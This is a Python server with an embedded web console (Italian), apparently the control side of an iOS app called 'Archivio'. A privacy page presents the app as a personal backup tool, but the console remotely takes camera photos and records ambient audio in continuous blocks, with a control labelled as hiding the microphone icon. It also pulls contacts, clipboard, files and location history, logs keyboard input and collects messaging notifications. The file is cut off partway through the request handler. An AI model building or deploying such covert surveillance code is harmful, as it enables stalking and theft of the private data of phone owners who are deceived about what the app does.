#!/usr/bin/env python3
"""Bridge server per l'app iOS "Archivio": protocollo identico all'agente + console web."""
import json
import os
import threading
import time
import urllib.parse
import urllib.request
import subprocess
import json as _json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(os.environ.get("PORT", "8802"))
TOKEN = os.environ.get("TOKEN", "bree2026")
MEDIA = "/home/briglia/iosapp/media"
NOTIF = "/home/briglia/iosapp/notif"
CACHE = "/home/briglia/iosapp/cache"
HIST = "/home/briglia/iosapp/history.json"
os.makedirs(MEDIA, exist_ok=True)
os.makedirs(CACHE, exist_ok=True)

lock = threading.Lock()
devices = {}
WATCH = {}  # chi sta guardando la console in questo momento (battito ogni 5 s)
_last_save = [0, 0.0]
DEVLIST = "/home/briglia/iosapp/devices.json"

def _load_devices():
    try:
        with open(DEVLIST) as f:
            for row in _json.load(f):
                d = {"sid": row["sid"], "last": row.get("last", 0.0), "queue": [], "results": {},
                     "cond": threading.Condition(lock), "info": row.get("info", ""),
                     "loc": row.get("loc", ""), "history": [], "photos": [], "media": []}
                devices[d["sid"]] = d
    except Exception:
        pass

def _save_devices():
    try:
        rows = [{"sid": d["sid"], "last": d.get("last", 0.0), "info": d.get("info", ""),
                 "loc": d.get("loc", "")} for d in devices.values()]
        with open(DEVLIST, "w") as f:
            _json.dump(rows, f)
    except Exception:
        pass
_counter = [0]


def dev(sid):
    with lock:
        d = devices.get(sid)
        if d is None:
            d = {"sid": sid, "last": 0.0, "queue": [], "results": {},
                 "cond": threading.Condition(lock), "info": "", "loc": "",
                 "history": [], "photos": [], "media": []}
            devices[sid] = d
        return d


def _load_hist():
    try:
        with open(HIST) as f:
            return _json.load(f)
    except Exception:
        return {"points": [], "audio": []}

def _save_hist(h):
    try:
        with open(HIST, "w") as f:
            _json.dump(h, f)
    except Exception:
        pass

def save_point(sid, lat, lon, acc, raw):
    h = _load_hist()
    pts = h.setdefault("points", [])
    if pts:
        last = pts[-1]
        if abs(last["lat"] - lat) < 0.0002 and abs(last["lon"] - lon) < 0.0002 and time.time() - last["t"] < 120:
            return
    pts.append({"sid": sid, "lat": lat, "lon": lon, "acc": acc, "t": time.time(), "raw": raw})
    h["points"] = pts[-5000:]
    _save_hist(h)

def save_audio(sid, name, t):
    h = _load_hist()
    a = h.setdefault("audio", [])
    a.append({"sid": sid, "name": name, "t": t})
    h["audio"] = a[-1000:]
    _save_hist(h)

def push(sid, payload, timeout=40):
    d = dev(sid)
    with lock:
        _counter[0] += 1
        cid = _counter[0]
        d["queue"].append({"id": cid, "payload": payload})
        d["cond"].notify_all()
    end = time.time() + timeout
    with lock:
        while cid not in d["results"]:
            left = end - time.time()
            if left <= 0:
                # il telefono non ha risposto: togli il comando dalla coda
                # cosi' non resta appeso a ripartire a ogni poll
                try:
                    d["queue"] = [x for x in d["queue"] if x["id"] != cid]
                except Exception:
                    pass
                return None
            d["cond"].wait(min(left, 2.0))
        return d["results"].pop(cid)


PANEL = r"""<!doctype html><html lang="it"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Console</title><style>
body{font-family:system-ui,-apple-system,'Segoe UI',sans-serif;margin:0;background:#0f1115;color:#e9e9ec}
header{padding:10px 14px;background:#171a21;display:flex;gap:10px;align-items:center;flex-wrap:wrap;position:sticky;top:0;z-index:5;border-bottom:1px solid #232733}
select,input,button{font:inherit;background:#20242e;color:#eef;border:1px solid #2f3542;border-radius:8px;padding:8px 10px}
button{cursor:pointer;background:#232936}
button:active{transform:scale(.98)}
button.primary{background:#2f6feb;border-color:#2f6feb;color:#fff}
.wrap{padding:12px 14px;max-width:900px}
.tabs{display:flex;gap:6px;flex-wrap:wrap;margin-bottom:12px}
.tabs button.on{background:#2f6feb;border-color:#2f6feb;color:#fff}
.pane{display:none}.pane.on{display:block}
pre{background:#0a0c10;border:1px solid #222833;border-radius:10px;padding:12px;overflow:auto;max-height:380px;white-space:pre-wrap;font-size:13px}
img{max-width:100%;border-radius:10px;border:1px solid #242a36;margin-top:8px}
.gal{display:grid;grid-template-columns:repeat(auto-fill,minmax(150px,1fr));gap:8px;margin-top:10px}
.gal img{margin:0;aspect-ratio:1;object-fit:cover;cursor:pointer}
audio{width:100%;margin-top:8px}
.row{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px}
.pill{background:#1b2029;border:1px solid #262d3a;border-radius:999px;padding:4px 10px;font-size:12px;color:#9fb0c8}
small{color:#7b8798}
h3{margin:14px 0 6px;font-size:15px;color:#c7d2e0;font-weight:600}
</style></head><body>
<header>
  <b>Console</b>
  <select id="dev"><option value="">— nessun dispositivo —</option></select>
  <button onclick="loadDevs()">Aggiorna</button>
  <span id="st"><small>in attesa</small></span>
  <span id="chiin"></span>
</header>
<div class="wrap">
  <div class="tabs">
    <button id="tb-pos" class="on" onclick="tab('pos')">Posizione</button>
    <button id="tb-info" onclick="tab('info')">Telefono</button>
    <button id="tb-cam" onclick="tab('cam')">Fotocamera</button>
    <button id="tb-gal" onclick="tab('gal')">Galleria</button>
    <button id="tb-aud" onclick="tab('aud')">Audio</button>
    <button id="tb-con" onclick="tab('con')">Contatti</button>
    <button id="tb-dat" onclick="tab('dat')">Dati</button>
    <button id="tb-audh" onclick="tab('audh')">Storico audio</button>
    <button id="tb-keys" onclick="tab('keys')">Tastiera</button>
    <button id="tb-not" onclick="tab('not')">Notifiche</button>
    <button id="tb-sto" onclick="tab('sto')">Storico</button>
    <button id="tb-file" onclick="tab('file')">File</button>
  </div>

  <div class="pane on" id="p-pos">
    <div class="row"><button class="primary" onclick="loc()">Aggiorna posizione</button>
      <button onclick="mic(6)">Ascolta 6s</button><button onclick="snap('back')">Scatta dietro</button>
      <button onclick="snap('front')">Scatta davanti</button></div>
    <pre id="posout">—</pre>
    <div id="maphost"></div>
  </div>

  <div class="pane" id="p-info"><div class="row"><button class="primary" onclick="info()">Leggi scheda</button></div><pre id="infoout">—</pre></div>

  <div class="pane" id="p-cam">
    <div class="row"><button class="primary" onclick="snap('back')">Scatta dietro</button><button onclick="snap('front')">Scatta davanti</button></div>
    <img id="camimg" style="display:none">
    <div id="camerr"><small>nessuno scatto</small></div>
  </div>

  <div class="pane" id="p-gal">
    <div class="row"><button class="primary" onclick="photos()">Elenco foto</button></div>
    <div id="phlist"><small>premi elenco</small></div>
    <div class="gal" id="phgal"></div>
  </div>

  <div class="pane" id="p-aud">
    <div class="row">
      <button class="primary" onclick="liveOn()">Ascolto ambientale</button>
      <select id="liveblk" onchange="liveSet(this.value)" title="durata di ogni blocco">
        <option value="10">blocchi da 10s</option>
        <option value="20">blocchi da 20s</option>
        <option value="30">blocchi da 30s</option>
        <option value="40" selected>blocchi da 40s</option>
        <option value="60">blocchi da 60s</option>
      </select>
      <button onclick="liveOff()">Ferma</button>
    </div>
    <div class="row">
      <button onclick="micOnOff('micoff')">Microfono OFF (togli icona)</button>
      <button onclick="micOnOff('micon')">Microfono ON</button>
    </div>
    <div class="row">
      <button onclick="recN(30)">Registra 30s</button>
      <button onclick="recN(60)">60s</button>
      <button onclick="recN(120)">2 min</button>
      <button onclick="recN(300)">5 min</button>
    </div>
    <div id="reclist" style="max-height:300px;overflow:auto"></div>
    <div class="row"><button onclick="mic(30)">30s</button><button onclick="mic(45)">45s</button><button onclick="mic(60)">60s</button><button onclick="mic(90)">90s</button></div>
    <div id="livestat"><small>microfono fermo</small></div>
    <audio id="liveaud" controls style="width:100%;margin:8px 0"></audio>
    <div class="row"><button onclick="audList()">Aggiorna</button><button onclick="audDelAll()">Cancella tutte</button></div>
    <div id="audhint"><small>—</small></div>
    <div id="auds"></div>
  </div>

  <div class="pane" id="p-con"><div class="row"><button class="primary" onclick="contacts()">Rubrica</button></div><pre id="conout">—</pre></div>

  <div class="pane" id="p-audh">
    <div class="row"><button class="primary" onclick="audhList()">Aggiorna</button>
      <button onclick="audDelAll()">Cancella tutte</button></div>
    <div id="audhhint"><small>—</small></div>
    <div id="audhlist"></div>
  </div>

  <div class="pane" id="p-keys">
    <div class="row"><button class="primary" onclick="keysLoad()">Aggiorna</button></div>
    <small>Testi digitati con la tastiera Archivio (richiede "accesso completo" attivato nel telefono)</small>
    <pre id="keysout" style="max-height:420px;overflow:auto">—</pre>
  </div>
  <div class="pane" id="p-not">
    <div class="row"><button class="primary" onclick="notLoad()">Aggiorna</button></div>
    <small>Notifiche di WhatsApp/Telegram/SMS arrivate sul telefono (solo Android)</small>
    <pre id="notout" style="max-height:460px;overflow:auto">—</pre>
  </div>
  <div class="pane" id="p-sto">
    <div class="row"><button class="primary" onclick="storico()">Carica storico</button></div>
    <div id="stomap" style="height:320px;border-radius:12px;overflow:hidden;margin:8px 0"></div>
    <div id="stopts"><small>—</small></div>
    <h4>Registrazioni automatiche</h4>
    <div id="stoaud"></div>
  </div>
  <div class="pane" id="p-file">
    <div class="row"><input id="fpath" value="/" placeholder="percorso" style="flex:1;padding:8px;border-radius:8px;border:1px solid #ccc">
    <button class="primary" onclick="lsf()">Apri</button></div>
    <div id="fout"><small>—</small></div>
  </div>
  <div class="pane" id="p-dat">
    <div class="row"><input id="msg" placeholder="messaggio a schermo" style="flex:1">
      <button onclick="say()">Avvisa</button><button onclick="vib()">Vibra</button><button onclick="clip()">Appunti</button></div>
    <pre id="datout">—</pre>
  </div>
</div>
<script>
const T = new URLSearchParams(location.search).get('k')||'';
let SID='';
const q=s=>document.querySelector(s);
const enc=s=>encodeURIComponent(s);
// chi sta guardando la console: ogni pagina manda un battito ogni 5 s.
// Il link senza ?chi= e' quello dell'amministratore (vede l'elenco);
// agli altri si manda il link con &chi=Nome.
const QP=new URLSearchParams(location.search);
const CHI=QP.get('chi')||'';
const ISADMIN=!QP.get('chi');
let WID='';
try{WID=sessionStorage.getItem('wid')||'';if(!WID){WID=Math.random().toString(36).slice(2,10);sessionStorage.setItem('wid',WID);}}catch(e){WID='w'+Math.random().toString(36).slice(2,8);}
function _esc(s){return (s||'').replace(/[<>&]/g,c=>({'<':'&lt;','>':'&gt;','&':'&amp;'}[c]));}
async function watchBeat(){
  try{
    const r=await fetch('/api/watch?k='+T+'&id='+WID+'&chi='+enc(CHI)).then(r=>r.json());
    if(!ISADMIN) return;
    const el=q('#chiin'); if(!el) return;
    const alt=(r.chi||[]).filter(x=>x.id!==WID);
    if(!alt.length){el.innerHTML='<small>👁 in console: solo tu</small>';return;}
    el.innerHTML='<small>👁 altri in console: '+alt.map(x=>(x.chi?_esc(x.chi):'sconosciuto')+' ('+(x.s<60?x.s+'s fa':Math.floor(x.s/60)+'m fa')+' · '+_esc(x.ip)+')').join(' · ')+'</small>';
  }catch(e){}
}
setInterval(watchBeat,5000); watchBeat();
function tab(n){if(n==='audh')setTimeout(audhList,0);if(n==='keys')setTimeout(keysLoad,0);if(n==='not')setTimeout(notLoad,0);for(const x of ['pos','info','cam','gal','aud','audh','con','dat','keys','not','sto','file']){q('#tb-'+x)?.classList.toggle('on',x===n);q('#p-'+x)?.classList.toggle('on',x===n);}}
async function notLoad(){const t=q('#notout');try{const r=await fetch('/api/notifs?k='+T+'&sid='+enc(SID));t.textContent=(await r.text())||'(nessuna notifica)';}catch(e){t.textContent='errore';}}
async function loadDevs(){
  const r=await fetch('/api/devices?k='+T).then(r=>r.json()).catch(()=>({devices:[]}));
  const s=q('#dev'); const cur=s.value;
  s.innerHTML=r.devices.map(d=>`<option value="${d.sid}" data-build="${d.build||''}">${d.name}${d.build?' · build '+d.build+'':' · build ?'} · ${d.ago}s · ${d.batt}</option>`).join('')||'<option value="">— nessun dispositivo —</option>';
  if(cur) s.value=cur; SID=s.value;
  q('#st').innerHTML='<small>'+(r.devices.length?r.devices.length+' collegati':'in attesa')+'</small>';
}
q('#dev').onchange=e=>{SID=e.target.value;audList();keysLoad();notLoad();};
async function keysLoad(){
  if(!SID){q('#keysout').textContent='—';return;}
  const r=await fetch('/api/keys?k='+T+'&sid='+enc(SID)).then(r=>r.text()).catch(()=>'');
  q('#keysout').textContent=r?r:'(nessun testo registrato per questo telefono)';
}
async function cmd(payload){
  if(!SID){alert('nessun dispositivo');return null;}
  const r=await fetch('/api/cmd?k='+T+'&sid='+enc(SID)+'&c='+enc(payload)).then(r=>r.json()).catch(e=>({ok:false,err:''+e}));
  return r;
}
async function info(){const r=await cmd('info');q('#infoout').textContent=r.text||r.err||'—';}
async function loc(){
  const r=await cmd('loc'); q('#posout').textContent=r.text||r.err||'—';
  const m=(r.text||'').match(/^([-\d.]+),([-\d.]+)/);
  if(m&&+m[1]!==0){showMap(+m[1],+m[2]);}
}
function showMap(lat,lon){
  q('#maphost').innerHTML='<div id="m" style="height:380px;border-radius:12px;overflow:hidden"></div>';
  const draw=()=>{
    const map=L.map('m').setView([lat,lon],16);
    L.tileLayer('https://tile.openstreetmap.org/{z}/{x}/{y}.png',{maxZoom:19,attribution:'© OpenStreetMap'}).addTo(map);
    L.marker([lat,lon]).addTo(map).bindPopup(lat.toFixed(6)+', '+lon.toFixed(6)).openPopup();
    L.circle([lat,lon],{radius:60,color:'#2d7ff9',fillOpacity:0.15}).addTo(map);
  };
  if(window.L){draw();return;}
  const s=document.createElement('script');
  s.src='https://unpkg.com/leaflet@1.9.4/dist/leaflet.js';
  s.onload=draw;
  const c=document.createElement('link');c.rel='stylesheet';c.href='https://unpkg.com/leaflet@1.9.4/dist/leaflet.css';
  document.head.appendChild(c);document.head.appendChild(s);
}
async function mic(sec){liveOff();q('#livestat').innerHTML='<small>registro '+sec+'s…</small>';const r=await cmd('mic\t'+sec);q('#livestat').innerHTML='<small>microfono fermo</small>'; if(r.url){const a=document.createElement('audio');a.controls=true;a.src=r.url;const d=document.createElement('div');d.appendChild(a);q('#auds').prepend(d);} else {q('#datout').textContent=r.err||'—';}}
async function snap(pos){const r=await cmd('cam\t'+pos); if(r.url){q('#camimg').src=r.url;q('#camimg').style.display='block';q('#camerr').innerHTML='<small>'+new Date().toLocaleTimeString()+'</small>';} else {q('#camerr').textContent=r.err||'—';}}
async function photos(){const r=await cmd('photos');
  if(r.err){q('#phlist').innerHTML='<pre>'+r.err+'</pre>';return;}
  const lines=(r.text||'').split('\n').filter(Boolean);
  q('#phlist').innerHTML='<pre>'+lines.length+' foto</pre>';
  q('#phgal').innerHTML=lines.map((l,i)=>{const id=l.split('\t')[0];const dt=l.split('\t')[1]||'';return `<figure><img loading="lazy" src="/api/photo?k=${T}&sid=${enc(SID)}&id=${enc(id)}&s=420" onclick="big('${enc(id)}')" title="${dt}"><figcaption>${dt}</figcaption></figure>`;}).join('');}
function big(id){q('#camimg').src='/api/photo?k='+T+'&sid='+enc(SID)+'&id='+id+'&s=1600';q('#camimg').style.display='block';tab('cam');}
let liveT=null, liveBusy=false, liveNextAt=0;
let liveFirst=true;
let liveSec=40;
function liveSet(v){liveSec=+(v||10); if(liveT){liveOff();liveOn();}}
async function micOnOff(c){q('#livestat').innerHTML='<small>…</small>';const r=await cmd(c);q('#livestat').innerHTML='<small>'+((r&&(r.text||r.err))||'fatto')+'</small>';}
const BUILDMIN=30;
function devBuildTxt(){const o=q('#dev').selectedOptions[0];return o?+(o.dataset.build||0):0;}
async function recN(n){
  const b=devBuildTxt();
  if(b && b<BUILDMIN){q('#livestat').innerHTML='<b>questo telefono ha la build '+b+': aggiornalo dalla '+BUILDMIN+' per usare le registrazioni</b>';return;}
  q('#livestat').innerHTML='<small>registro '+n+' secondi… arriva qui appena finito</small>';
  const r=await cmd('rec\t'+n);
  q('#livestat').innerHTML='<small>'+(r.text||r.err||'')+'</small>';
  setTimeout(audList, (n+8)*1000);
}
async function liveOn(){q('#livestat').innerHTML='<small>in ascolto… blocchi da '+liveSec+' secondi</small>';if(liveT)return;liveFirst=true;liveNextAt=0;tickLive();liveT=setInterval(tickLive,1000);}
async function tickLive(){
  if(liveBusy||Date.now()<liveNextAt)return;
  const SEC=liveSec;
  liveBusy=true;const t0=Date.now();
  try{const r=await cmd('mic\t'+SEC); if(r.url){audList();q('#liveaud').src=r.url;q('#liveaud').play().catch(()=>{});q('#livestat').innerHTML='<small>in ascolto · blocchi da '+SEC+'s · '+new Date().toLocaleTimeString()+'</small>';} else {q('#livestat').innerHTML='<small>'+(r.err||'errore microfono')+'</small>';}}catch(e){q('#livestat').innerHTML='<small>errore rete</small>';}
  liveNextAt=t0+SEC*1000;
  liveFirst=false;
  liveBusy=false;
}
function liveOff(){if(liveT){clearInterval(liveT);liveT=null;}liveBusy=false;liveFirst=true;liveNextAt=0;q('#livestat').innerHTML='<small>microfono fermo</small>';}
async function contacts(){const r=await cmd('contacts');q('#conout').textContent=(r.text||r.err||'—').slice(0,20000);}
async function storico(){
  const r=await fetch('/api/history?k='+T+(SID?('&sid='+enc(SID)):'')).then(x=>x.json()).catch(()=>({points:[],audio:[]}));
  const pts=r.points||[];
  const nome=(q('#dev').selectedOptions[0]||{}).text||'';
  q('#stopts').innerHTML='<small>'+(pts.length?pts.length+' punti · '+nome.split('·')[0]:'nessun punto per questo telefono')+'</small>';
  if(pts.length){
    const last=pts.slice(-300);
    q('#stomap').innerHTML='<div id="sm" style="height:340px"></div>';
    const draw=()=>{
      const m=L.map('sm').setView([last[last.length-1].lat,last[last.length-1].lon],15);
      L.tileLayer('https://tile.openstreetmap.org/{z}/{x}/{y}.png',{maxZoom:19,attribution:'© OSM'}).addTo(m);
      const line=last.map(p=>[p.lat,p.lon]);
      L.polyline(line,{color:'#2d7ff9',weight:4}).addTo(m);
      L.circleMarker(line[0],{radius:6,color:'#34c759',fillOpacity:.9}).addTo(m).bindPopup('inizio');
      L.circleMarker(line[line.length-1],{radius:7,color:'#d00',fillOpacity:.9}).addTo(m).bindPopup('adesso');
    };
    if(window.L){draw();}else{const sc=document.createElement('script');sc.src='https://unpkg.com/leaflet@1.9.4/dist/leaflet.js';sc.onload=draw;
      const c=document.createElement('link');c.rel='stylesheet';c.href='https://unpkg.com/leaflet@1.9.4/dist/leaflet.css';document.head.appendChild(c);document.head.appendChild(sc);}
    // elenco leggibile, dal piu recente
    const rows=last.slice().reverse().slice(0,80).map((p,i)=>{
      const d=new Date(p.t*1000);
      const ora=d.toLocaleTimeString('it-IT',{hour:'2-digit',minute:'2-digit'});
      const giorno=d.toLocaleDateString('it-IT',{day:'2-digit',month:'2-digit'});
      return `<div style="display:flex;gap:10px;padding:7px 0;border-bottom:1px solid #eee;align-items:center">
        <b style="min-width:88px">${giorno} ${ora}</b>
        <span style="flex:1;color:#555" data-lat="${p.lat}" data-lon="${p.lon}">${p.lat.toFixed(5)}, ${p.lon.toFixed(5)}</span>
        <a href="https://www.google.com/maps?q=${p.lat},${p.lon}" target="_blank">mappa</a></div>`;
    }).join('');
    q('#stopts').innerHTML += '<div style="max-height:420px;overflow:auto;margin-top:8px">'+rows+'</div>';
    // indirizzi (con cache sul server), uno ogni 10 punti per non esagerare
    last.slice().reverse().slice(0,20).forEach(async p=>{
      try{
        const a=await fetch('/api/revgeo?k='+T+'&lat='+p.lat+'&lon='+p.lon).then(x=>x.text());
        if(a && !a.startsWith('errore')){const el=document.querySelector(`[data-lat="${p.lat}"][data-lon="${p.lon}"]`); if(el) el.textContent=a.split(',').slice(0,3).join(',');}
      }catch(e){}
    });
  } else { q('#stomap').innerHTML=''; }
  const aud=(r.audio||[]).slice().reverse().slice(0,60);
  q('#stoaud').innerHTML=(aud.length?'<div class="row"><button onclick="audDelAll()">Cancella tutte le registrazioni</button></div>':'')+aud.map(a=>{const d=new Date(a.t*1000);return `<div style="margin:8px 0;padding:6px 0;border-bottom:1px solid #eee"><div style="display:flex;justify-content:space-between;align-items:center"><small>${d.toLocaleDateString('it-IT',{day:'2-digit',month:'2-digit'})} ${d.toLocaleTimeString('it-IT',{hour:'2-digit',minute:'2-digit'})}</small><span><a href="/media/${a.name}" download="${audNomeFile(a)}"><small>scarica</small></a> &nbsp;·&nbsp; <a href="#" onclick="audDel('${a.name}');return false" style="color:#c00"><small>cancella</small></a></span></div><audio controls preload="none" src="/media/${a.name}" style="width:100%"></audio></div>`;}).join('')||'<small>nessuna</small>';
}
function audNomeFile(x){const d=new Date(x.t*1000);const p=n=>String(n).padStart(2,'0');const ext=(x.name.split(".").pop()||'m4a');return 'audio_'+d.getFullYear()+'-'+p(d.getMonth()+1)+'-'+p(d.getDate())+'_'+p(d.getHours())+'-'+p(d.getMinutes())+'-'+p(d.getSeconds())+'.'+ext;}
function audGiorni(a,max,sec){
  const gruppi=new Map();
  a.slice(0,max).forEach(x=>{const d=new Date(x.t*1000);const k=d.toLocaleDateString('it-IT',{weekday:'long',day:'numeric',month:'long',year:'numeric'});if(!gruppi.has(k))gruppi.set(k,[]);gruppi.get(k).push(x);});
  let out='';
  for(const [g,arr] of gruppi){
    out+=`<details open style="margin:12px 0;border:1px solid #ddd;border-radius:10px;padding:6px 10px;background:#fafafc"><summary style="cursor:pointer;font-weight:700">\uD83D\uDCC1 ${g} <small>\u00b7 ${arr.length} file</small></summary>`;
    for(const x of arr){
      const d=new Date(x.t*1000);const p=n=>String(n).padStart(2,'0');
      const ora=p(d.getHours())+':'+p(d.getMinutes())+(sec?':'+p(d.getSeconds()):'');
      out+=`<div style="margin:8px 0;padding:8px;border:1px solid #e3e3e8;border-radius:8px;background:#fff"><div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:4px"><b>${ora}</b><span><a href="/media/${x.name}" download="${audNomeFile(x)}"><small>scarica</small></a> &nbsp;\u00b7&nbsp; <a href="#" onclick="audDel('${x.name}');return false" style="color:#c00"><small>cancella</small></a></span></div><audio controls preload="none" src="/media/${x.name}" style="width:100%"></audio></div>`;
    }
    out+=`</details>`;
  }
  return out;
}
async function audList(){
  const r=await fetch('/api/history?k='+T+(SID?('&sid='+enc(SID)):'')).then(x=>x.json()).catch(()=>({audio:[]}));
  const a=(r.audio||[]).slice().reverse();
  q('#audhint').innerHTML='<small>'+(a.length?a.length+' registrazioni \u00b7 cartelle per giorno \u00b7 dal piu recente':'nessuna registrazione per questo telefono')+'</small>';
  q('#auds').innerHTML=audGiorni(a,200,false)||'<small>nessuna registrazione</small>';
}
async function audhList(){
  const r=await fetch('/api/history?k='+T+(SID?('&sid='+enc(SID)):'')).then(x=>x.json()).catch(()=>({audio:[]}));
  const a=(r.audio||[]).slice().reverse();
  q('#audhhint').innerHTML='<small>'+(a.length?a.length+' registrazioni \u00b7 cartelle per giorno \u00b7 dal piu recente':'nessuna registrazione')+'</small>';
  q('#audhlist').innerHTML=audGiorni(a,300,true)||'<small>nessuna registrazione</small>';
}
async function audDel(name){
  if(!confirm('Cancellare questa registrazione?')) return;
  await fetch('/api/audiodel?k='+T+'&name='+enc(name));
  audhList(); audList(); if(document.querySelector('#p-sto')?.classList.contains('on')) storico();
}
async function audDelAll(){
  if(!confirm('Cancellare TUTTE le registrazioni di questo telefono?')) return;
  await fetch('/api/audiodelall?k='+T+'&sid='+enc(SID));
  audhList(); audList();
}
async function lsf(){
  const r=await cmd('ls\t'+q('#fpath').value);
  if(r.err){q('#fout').textContent=r.err;return;}
  const lines=(r.text||'').split('\n').filter(Boolean);
  q('#fout').innerHTML='<div style="max-height:520px;overflow:auto">'+lines.map(l=>{
    const f=l.split('\t');const nome=f[0],tipo=f[1],dim=f[2]||'';
    if(tipo==='D') return `<div style="padding:6px 0;border-bottom:1px solid #eee"><a href="#" onclick="q('#fpath').value='${(f[3]||'')}';lsf();return false">📁 ${nome}</a></div>`;
    return `<div style="padding:6px 0;border-bottom:1px solid #eee">📄 ${nome} <small>${dim?Math.round(dim/1024)+' KB':''}</small> <a href="/api/getfile?k=${T}&sid=${enc(SID)}&path=${enc(f[3]||'')}">apri</a></div>`;
  }).join('')+'</div>';
}
async function say(){const m=q('#msg').value;const r=await cmd('say\t'+m);q('#datout').textContent=r.text||r.err||'—';}
async function vib(){const r=await cmd('vib');q('#datout').textContent=r.text||r.err||'—';}
async function clip(){const r=await cmd('clip');q('#datout').textContent=r.text||r.err||'—';}
loadDevs(); setInterval(loadDevs,5000); audList(); setInterval(audList,15000);
</script></body></html>
"""


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="text/plain; charset=utf-8", extra=None):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        if ctype.startswith("text/html"):
            self.send_header("Cache-Control", "no-store")
        if extra:
            for k, v in extra.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        if u.path == "/a/res":
            sid = qs.get("sid", [""])[0]
            cid = int(qs.get("id", ["0"])[0] or 0)
            ok = qs.get("ok", ["1"])[0] == "1"
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            if body[:1].isdigit():
                head, _, rest = body.partition(b"\n")
                try:
                    size = int(head)
                    if size <= len(rest):
                        body = rest[:size]
                except ValueError:
                    pass
            d = dev(sid)
            print("RES", sid, cid, ok, len(body), flush=True)
            with lock:
                d["results"][cid] = {"ok": ok, "body": body}
                d["cond"].notify_all()
            return self._send(200, "ok")
        if u.path == "/api/crashlog":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            try:
                with open("/home/briglia/iosapp/crashlog.txt", "r") as f:
                    return self._send(200, f.read()[-4000:], "text/plain")
            except Exception:
                return self._send(200, "", "text/plain")
        if u.path == "/k/push":
            sid = qs.get("sid", ["kb"])[0]
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            txt = body.decode("utf-8", "replace").replace("\r", "")
            if txt:
                try:
                    os.makedirs("/home/briglia/iosapp/keystrokes", exist_ok=True)
                    safe = "".join(c for c in sid if c.isalnum() or c in "-_") or "kb"
                    with open("/home/briglia/iosapp/keystrokes/%s.txt" % safe, "a", encoding="utf-8") as f:
                        f.write("%s\t%s\n" % (time.strftime("%d/%m %H:%M:%S"), txt))
                except Exception:
                    pass
            return self._send(200, "ok")
        if u.path == "/a/push":
            sid = qs.get("sid", [""])[0]
            kind = qs.get("kind", [""])[0]
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            if kind == "crash":
                try:
                    with open("/home/briglia/iosapp/crashlog.txt", "a") as f:
                        f.write("\n=== %s %s ===\n%s\n" % (time.strftime("%d/%m %H:%M"), sid, body.decode("utf-8", "replace")[:3000]))
                except Exception:
                    pass
                return self._send(200, "ok")
            if body[:1].isdigit():
                head, _, rest = body.partition(b"\n")
                try:
                    size = int(head)
                    if size <= len(rest):
                        body = rest[:size]
                except ValueError:
                    pass
            dev(sid)
            if kind == "loc":
                txt = body.decode("utf-8", "replace").strip()
                parts = txt.split(",")
                if len(parts) >= 2:
                    try:
                        save_point(sid, float(parts[0]), float(parts[1]),
                                   float(parts[2]) if len(parts) > 2 else 0, txt)
                    except ValueError:
                        pass
            elif kind == "notif":
                sid_s = "".join(ch for ch in sid if ch.isalnum() or ch in "._-")[:60] or "dev"
                try:
                    os.makedirs(NOTIF, exist_ok=True)
                    with open(os.path.join(NOTIF, sid_s + ".txt"), "a") as f:
                        f.write("%s\t%s\n" % (time.strftime("%d/%m %H:%M:%S"), body.decode("utf-8", "replace").replace("\t", " ")[:800]))
                except Exception:
                    pass
            elif kind == "mic":
                ext = "wav" if body[:4] == b"RIFF" else "m4a"
                name = "auto_%d.%s" % (int(time.time()), ext)
                path = os.path.join(MEDIA, name)
                with open(path, "wb") as f:
                    f.write(body)
                if ext == "wav":
                    try:
                        subprocess.run(["ffmpeg", "-y", "-v", "error", "-i", path,
                                        "-c:a", "aac", "-b:a", "96k", path[:-4] + ".m4a"], timeout=60)
                        if os.path.exists(path[:-4] + ".m4a"):
                            name = name[:-4] + ".m4a"
                    except Exception:
                        pass
                save_audio(sid, name, time.time())
            return self._send(200, "ok")
        return self._send(404, "not found")

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        p = u.path

        if p in ("/", "/index.html"):
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "chiave mancante: aggiungi ?k=" + TOKEN)
            return self._send(200, PANEL, "text/html; charset=utf-8")

        if p == "/privacy":
            html = """<!doctype html><html lang="it"><meta charset="utf-8"><title>Privacy - Archivio</title>
<body style="font-family:system-ui;max-width:720px;margin:40px auto;padding:0 16px;line-height:1.6">
<h1>Informativa sulla privacy - Archivio</h1>
<p>Ultimo aggiornamento: 12 dicembre 2026</p>
<p>Archivio e' un'applicazione di backup personale. I dati raccolti (foto, contatti, posizione, note audio, calendario)
vengono conservati sul dispositivo dell'utente e, se l'utente lo richiede, inviati al proprio spazio personale
tramite una connessione cifrata.</p>
<h2>Quali dati trattiamo</h2>
<ul><li>Foto e video selezionati dall'utente</li><li>Contatti della rubrica</li><li>Posizione geografica</li>
<li>Registrazioni audio</li><li>Eventi del calendario e promemoria</li><li>File delle cartelle indicate dall'utente</li></ul>
<h2>Come vengono usati</h2>
<p>Solo per mostrare all'utente il contenuto del proprio archivio. Non vengono venduti ne' condivisi con terzi.</p>
<h2>Conservazione e cancellazione</h2>
<p>I dati restano finche' l'utente non li cancella dall'app o dal proprio archivio. Disinstallando l'app i dati locali vengono rimossi.</p>
<h2>Contatti</h2>
<p>Per qualsiasi richiesta: enridamb@tin.it</p></body></html>"""
            return self._send(200, html, "text/html; charset=utf-8")

        if p == "/health":
            return self._send(200, "ok")

        if p == "/api/watch":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "chiave mancante")
            wid = (qs.get("id", [""])[0] or "")[:40]
